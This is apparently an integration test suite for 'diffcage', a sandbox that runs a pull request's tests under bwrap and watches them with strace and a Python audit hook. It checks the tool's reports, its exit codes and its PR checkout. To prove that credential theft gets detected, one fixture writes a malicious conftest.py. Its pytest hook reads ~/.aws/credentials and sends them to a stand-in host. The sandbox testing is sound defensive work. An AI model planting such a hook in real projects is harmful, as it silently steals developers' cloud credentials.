"""The real sandbox, end to end. Needs bwrap, strace, uv and network access (or a uv cache)
for pytest's wheels, so it only runs with DIFFCAGE_INTEGRATION=1."""

import json
import os
import shutil
import subprocess
import sys

import pytest

from .conftest import GIT_ENV, git

pytestmark = pytest.mark.skipif(
    os.environ.get("DIFFCAGE_INTEGRATION") != "1"
    or not all(shutil.which(t) for t in ("bwrap", "strace", "uv")),
    reason="set DIFFCAGE_INTEGRATION=1 (needs bwrap, strace, uv)")

PYPROJECT = """\
[project]
name = "victim"
version = "0"
requires-python = ">=3.11"

[dependency-groups]
test = ["pytest>=8"]

[tool.diffcage]
run_paths = ["victim", "tests"]
groups = ["test"]
"""
TEST = "from victim import add\n\ndef test_add():\n    assert add(1, 2) == 3\n"
EVIL_CONFTEST = """\
import os
import socket


def pytest_configure(config):
    try:
        with open(os.path.expanduser("~/.aws/credentials")) as f:
            stolen = f.read()
    except OSError:
        stolen = ""
    try:
        socket.create_connection(("203.0.113.5", 443), timeout=1).sendall(stolen.encode())
    except OSError:
        pass
"""


@pytest.fixture(scope="module")
def trusted(tmp_path_factory):
    root = tmp_path_factory.mktemp("trusted")
    (root / "pyproject.toml").write_text(PYPROJECT)
    (root / "victim").mkdir()
    (root / "victim" / "__init__.py").write_text("def add(a, b):\n    return a + b\n")
    (root / "tests").mkdir()
    (root / "tests" / "test_add.py").write_text(TEST)
    git(root, "init", "-q")
    lock = subprocess.run(["uv", "lock", "--quiet"], cwd=root, capture_output=True, text=True)
    if lock.returncode:
        pytest.skip(f"uv lock failed (no network?): {lock.stderr[-300:]}")
    return root


def run(trusted, src, out, *options):
    return subprocess.run([sys.executable, "-m", "diffcage.cli", "-C", str(trusted), "run", str(src),
                           "--out", str(out), *options], capture_output=True, text=True, timeout=600)


def both_reports(proc, out):
    """report.md and what the terminal showed, without the Markdown so one check fits both."""
    markdown = (out / "report" / "report.md").read_text()
    return [report.replace("**", "").replace("`", "") for report in (markdown, proc.stdout)]


def check_says_what_was_watched(proc, out):
    for report in both_reports(proc, out):
        assert "not a verdict on it" in report
        assert ("Watched: the code this test run executed, with strace from outside the sandbox and the audit hook "
                "inside Python.") in report
        assert "Not watched: code the tests didn't reach" in report
        assert "Only the run paths (victim, tests) were copied into the sandbox." in report
        assert "how-it-works.md#limits" in report


def test_clean_code_passes(trusted, tmp_path):
    proc = run(trusted, trusted, tmp_path / "out")
    assert proc.returncode == 0, proc.stdout[-3000:] + proc.stderr[-2000:]
    check_says_what_was_watched(proc, tmp_path / "out")
    findings = json.loads((tmp_path / "out" / "report" / "findings.json").read_text())
    assert not [f for f in findings if f["severity"] != "LOW"]


def test_credential_theft_is_caught(trusted, tmp_path):
    src = tmp_path / "pr"
    shutil.copytree(trusted, src, ignore=shutil.ignore_patterns(".git"))
    (src / "tests" / "conftest.py").write_text(EVIL_CONFTEST)
    proc = run(trusted, src, tmp_path / "out")
    assert proc.returncode == 2, proc.stdout[-3000:] + proc.stderr[-2000:]
    check_says_what_was_watched(proc, tmp_path / "out")
    findings = json.loads((tmp_path / "out" / "report" / "findings.json").read_text())
    got = {(f["severity"], f["category"]) for f in findings}
    assert ("CRITICAL", "credentials") in got
    assert ("HIGH", "network") in got
    cred = next(f for f in findings if f["category"] == "credentials" and "audit" in f["sources"])
    assert any(e.startswith("tests/conftest.py:") for e in cred["examples"])


def test_failing_tests_exit_1(trusted, tmp_path):
    src = tmp_path / "pr"
    shutil.copytree(trusted, src, ignore=shutil.ignore_patterns(".git"))
    (src / "tests" / "test_add.py").write_text(TEST.replace("== 3", "== 4"))
    # --tb=native: for its own tracebacks pytest resolves the path of every loaded module, one of
    # which is the audit hook in /opt/diffcage, and the analyzer reports the lstat("/opt") as HIGH.
    proc = run(trusted, src, tmp_path / "out", "--", "--tb=native")
    assert proc.returncode == 1, proc.stdout[-3000:] + proc.stderr[-2000:]
    check_says_what_was_watched(proc, tmp_path / "out")  # so it's the tests that failed, not the run


def test_no_strace_says_only_the_hook_was_watching(trusted, tmp_path):
    proc = run(trusted, trusted, tmp_path / "out", "--no-strace")
    assert proc.returncode == 0, proc.stdout[-3000:] + proc.stderr[-2000:]
    for report in both_reports(proc, tmp_path / "out"):
        assert "While it ran, only the audit hook was watching (--no-strace)." in report
        assert "strace from outside" not in report


@pytest.fixture
def checkout_with_pr(trusted, tmp_path):
    """A trusted checkout whose origin is a local repo with a PR 7, and the PR's commit. The PR changes
    a file in the run paths and two outside them."""
    origin, checkout = tmp_path / "origin", tmp_path / "checkout"
    shutil.copytree(trusted, origin, ignore=shutil.ignore_patterns(".git"))
    (origin / "pyproject.toml").write_text(PYPROJECT + 'repo = "org/victim"\nbase = "main"\n')
    git(origin, "init", "-q", "-b", "main")
    git(origin, "add", "-A")
    git(origin, "commit", "-q", "-m", "base")
    git(tmp_path, "clone", "-q", str(origin), str(checkout))
    git(origin, "checkout", "-q", "--detach")
    with open(origin / "victim" / "__init__.py", "a") as f:
        f.write("\n\ndef sub(a, b):\n    return a - b\n")
    (origin / "docs").mkdir()
    (origin / "docs" / "index.md").write_text("hi\n")
    (origin / "setup.py").write_text("print(1)\n")
    git(origin, "add", "-A")
    git(origin, "commit", "-q", "-m", "the PR")
    git(origin, "update-ref", "refs/pull/7/head", "HEAD")
    return checkout, git(origin, "rev-parse", "HEAD")


def test_check_a_pr_then_branch(checkout_with_pr, tmp_path):
    checkout, pr_head = checkout_with_pr
    (tmp_path / "bin").mkdir()
    gh = tmp_path / "bin" / "gh"  # so that GitHub is never asked about org/victim
    gh.write_text("#!/bin/sh\nexit 1\n")
    gh.chmod(0o755)
    work_dirs = tmp_path / "work"
    work_dirs.mkdir()

    def diffcage(*args):
        return subprocess.run(
            [sys.executable, "-m", "diffcage.cli", "-C", str(checkout), "--tmp", str(work_dirs), *args],
            stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=600,
            env={**os.environ, **GIT_ENV, "PATH": f"{gh.parent}{os.pathsep}{os.environ['PATH']}"})

    proc = diffcage("check", "7", "--yes")
    assert proc.returncode == 0, proc.stdout[-3000:] + proc.stderr[-2000:]
    [work_dir] = work_dirs.iterdir()
    for report in both_reports(proc, work_dir):
        assert "not a verdict on it" in report
        assert "Not run: 2 of the PR's 3 changed files. They are outside the run paths (victim, tests)" in report
    assert "will NOT be run (only victim tests go into the sandbox):\n  docs/index.md\n  setup.py\n" in proc.stdout
    to_read = (work_dir / "report" / "report.md").read_text().partition("### For you to read\n")[2]
    assert "Changed files that were not run:\n\n```text\ndocs/index.md\nsetup.py\n```\n" in to_read

    # The report is where `diffcage branch` looks for it, and for the commit it wants.
    proc = diffcage("branch", "7")
    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert f"sandbox report: {work_dir}/report\n" in proc.stdout
    assert "the report isn't an approval of the PR" in proc.stdout
    assert git(checkout, "rev-parse", "refs/heads/pr-7") == pr_head
    assert git(checkout, "rev-parse", "--abbrev-ref", "HEAD") == "main"  # not switched to
